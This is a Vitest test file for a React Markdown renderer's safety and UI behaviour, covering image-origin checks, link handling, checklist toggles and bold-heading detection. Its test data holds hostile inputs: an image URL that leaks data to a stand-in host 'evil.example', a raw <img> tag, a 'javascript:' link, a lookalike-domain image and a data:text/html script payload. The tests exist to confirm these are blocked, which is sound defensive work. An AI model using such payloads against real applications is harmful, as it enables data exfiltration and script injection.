import { createElement, isValidElement, type ReactElement, type ReactNode } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { Checkbox } from "@otterflo/ui/components/checkbox";
import { AppLinksContext, isPlainClick, type AppLinks } from "../app-links";
import MarkdownRenderer, { isBoldHeading, markdownComponents, markdownElement } from "../renderer";
import { decideImage, markdownUrlTransform } from "../urls";

const APP = "http://app.otterflo.test";
const STORAGE = "http://storage.otterflo.test";

function render(text: string, onToggleTask?: (line: number) => void): string {
  return renderToStaticMarkup(createElement(MarkdownRenderer, { text, imageOrigins: [APP, STORAGE], base: APP, onToggleTask }));
}

type CheckboxProps = { checked: boolean; disabled: boolean; onCheckedChange?: (checked: boolean) => void; "aria-label": string };

/**
 * The kit checkboxes in the tree react-markdown builds, without a DOM: the renderer's own parts
 * have no hooks, so they are expanded by calling them; the walk stops at the kit checkbox.
 */
function checkboxes(node: ReactNode, found: ReactElement<CheckboxProps>[] = []): ReactElement<CheckboxProps>[] {
  if (Array.isArray(node)) {
    for (const child of node) checkboxes(child as ReactNode, found);
    return found;
  }
  if (!isValidElement<{ children?: ReactNode }>(node)) return found;
  if (node.type === Checkbox) {
    found.push(node as ReactElement<CheckboxProps>);
    return found;
  }
  if (typeof node.type === "function") return checkboxes((node.type as (props: unknown) => ReactNode)(node.props), found);
  return checkboxes(node.props.children, found);
}

describe("safe Markdown", () => {
  it("never loads a remote image: a reply that hides data in an image URL makes no request", () => {
    const html = render("Done.\n\n![](https://evil.example/?d=x)");
    expect(html).not.toMatch(/<img/i);
    expect(html).not.toMatch(/src=/i);
    // It shows as a link with the host, which the person may choose to open.
    expect(html).toContain('href="https://evil.example/?d=x"');
    expect(html).toContain("evil.example");
    expect(html).toContain('rel="noreferrer noopener"');
  });

  it("loads images from the app, the storage service, data: and blob:", () => {
    expect(render("![chart](/files/chart.png)")).toContain(`<img src="${APP}/files/chart.png"`);
    expect(render(`![scan](${STORAGE}/v1/nodes/1/content)`)).toContain(`<img src="${STORAGE}/v1/nodes/1/content"`);
    expect(render("![dot](data:image/png;base64,iVBORw0KGgo=)")).toContain('<img src="data:image/png;base64,iVBORw0KGgo="');
    expect(render("![local](blob:http://app.otterflo.test/1b2c)")).toContain('<img src="blob:http://app.otterflo.test/1b2c"');
  });

  it("ignores raw HTML, so an <img> tag can't sneak past", () => {
    const html = render('Look <img src="https://evil.example/x.png"> here');
    expect(html).not.toMatch(/<img/i);
  });

  it("drops javascript: links and opens the others in a new tab", () => {
    const html = render("[click](javascript:alert(1)) and [docs](https://example.com/docs)");
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain('href=""');
    expect(html).toContain("<span>click</span>");
    expect(html).toMatch(/<a [^>]*href="https:\/\/example\.com\/docs"[^>]*>docs<\/a>/);
    expect(html).toMatch(/<a [^>]*target="_blank"[^>]*>docs<\/a>/);
  });

  it("opens a link to one of the workspace's items in this tab inside a workspace, and any other link in a new tab", () => {
    const app: AppLinks = { opens: (href) => href.startsWith(`${APP}/w/acme/`), open: () => undefined };
    const text = `See [MKT-1](${APP}/w/acme/tasks/MKT-1) and [docs](https://example.com/docs).`;
    const inside = renderToStaticMarkup(createElement(AppLinksContext.Provider, { value: app }, createElement(MarkdownRenderer, { text, imageOrigins: [APP], base: APP })));
    expect(inside).toMatch(new RegExp(`<a [^>]*href="${APP}/w/acme/tasks/MKT-1"[^>]*>MKT-1</a>`));
    expect(inside).not.toMatch(/<a [^>]*target="_blank"[^>]*>MKT-1<\/a>/);
    expect(inside).toMatch(/<a [^>]*target="_blank"[^>]*>docs<\/a>/);
    // Outside a workspace (no provider), every link opens in a new tab.
    expect(render(text)).toMatch(/<a [^>]*target="_blank"[^>]*>MKT-1<\/a>/);
  });

  it("opens in this tab on a plain click only: ⌘, Ctrl, Shift, Alt and other buttons are the browser's", () => {
    const click = { button: 0, metaKey: false, ctrlKey: false, shiftKey: false, altKey: false, defaultPrevented: false };
    expect(isPlainClick(click)).toBe(true);
    for (const other of [{ metaKey: true }, { ctrlKey: true }, { shiftKey: true }, { altKey: true }, { button: 1 }, { defaultPrevented: true }]) {
      expect(isPlainClick({ ...click, ...other }), JSON.stringify(other)).toBe(false);
    }
  });

  it("shows keyboard focus on links one shade darker, never a browser ring", () => {
    const link = /<a [^>]*class="([^"]*)"[^>]*>docs<\/a>/.exec(render("[docs](https://example.com/docs)"))?.[1] ?? "";
    expect(link.split(" ")).toEqual(expect.arrayContaining(["outline-none", "focus-visible:text-primary-hover", "focus-visible:underline"]));
    expect(link).not.toMatch(/ring/);
  });

  it("ticks a checklist item through onToggleTask, with the item's line in the text", () => {
    const lines: number[] = [];
    const text = "Steps\n\n- [ ] Draft the plan\n- [x] Share it\n  - [ ] Ask Sam\n\n1. [ ] Ship";
    const parts = markdownComponents({ policy: { origins: [APP] }, base: APP, onToggleTask: (line) => lines.push(line) });
    const boxes = checkboxes(markdownElement(text, parts));
    expect(boxes.map((box) => [box.props["aria-label"], box.props.checked, box.props.disabled])).toEqual([
      ["Draft the plan", false, false],
      ["Share it", true, false],
      ["Ask Sam", false, false],
      ["Ship", false, false],
    ]);
    for (const box of boxes) box.props.onCheckedChange?.(!box.props.checked);
    expect(lines).toEqual([3, 4, 5, 7]);

    // In the page: a focusable checkbox, and no native GFM input left behind.
    const html = render(text, () => {});
    expect(html.match(/role="checkbox"/g)).toHaveLength(4);
    expect(html).not.toMatch(/aria-disabled="true"/);
    expect(html).not.toMatch(/<input[^>]*disabled/);
    expect(html.match(/role="checkbox" tabindex="0"/g)).toHaveLength(4);
  });

  it("keeps checklists read-only without onToggleTask", () => {
    const parts = markdownComponents({ policy: { origins: [APP] }, base: APP });
    const boxes = checkboxes(markdownElement("- [ ] Draft the plan\n- [x] Share it", parts));
    expect(boxes.map((box) => [box.props.checked, box.props.disabled, box.props.onCheckedChange])).toEqual([
      [false, true, undefined],
      [true, true, undefined],
    ]);
    const html = render("- [ ] Draft the plan\n- [x] Share it");
    expect(html.match(/aria-disabled="true"/g)).toHaveLength(2);
    expect(html).not.toMatch(/tabindex="0"/);
  });

  it("decides images by origin, not by how the URL looks", () => {
    const policy = { origins: [APP] };
    expect(decideImage("https://app.otterflo.test.evil.example/a.png", policy, APP)).toEqual({
      load: false,
      href: "https://app.otterflo.test.evil.example/a.png",
      host: "app.otterflo.test.evil.example",
    });
    expect(decideImage("data:text/html;base64,PHNjcmlwdD4=", policy, APP)).toMatchObject({ load: false });
    expect(decideImage("ftp://files.example/a.png", policy, APP)).toEqual({ load: false, href: null, host: null });
    expect(markdownUrlTransform("data:image/png;base64,AAAA", "src")).toBe("data:image/png;base64,AAAA");
    expect(markdownUrlTransform("data:image/png;base64,AAAA", "href")).toBe("");
  });
});

describe("isBoldHeading: a lone bold line read as a section's name", () => {
  const p = (...children: unknown[]) => ({ type: "element", tagName: "p", children }) as never;
  const strong = (text: string) => ({ type: "element", tagName: "strong", children: [{ type: "text", value: text }] });
  it("takes a short all-bold line", () => {
    expect(isBoldHeading(p(strong("Setup")))).toBe(true);
    expect(isBoldHeading(p(strong("What Jordan needs to approve")))).toBe(true);
  });
  it("leaves emphasis, lead-ins and sentences alone", () => {
    expect(isBoldHeading(p(strong("Don't push on Fridays.")))).toBe(false);
    expect(isBoldHeading(p(strong("Note:"), { type: "text", value: " text after it" }))).toBe(false);
    expect(isBoldHeading(p(strong("x".repeat(81))))).toBe(false);
    expect(isBoldHeading(p({ type: "text", value: "plain" }))).toBe(false);
  });
});
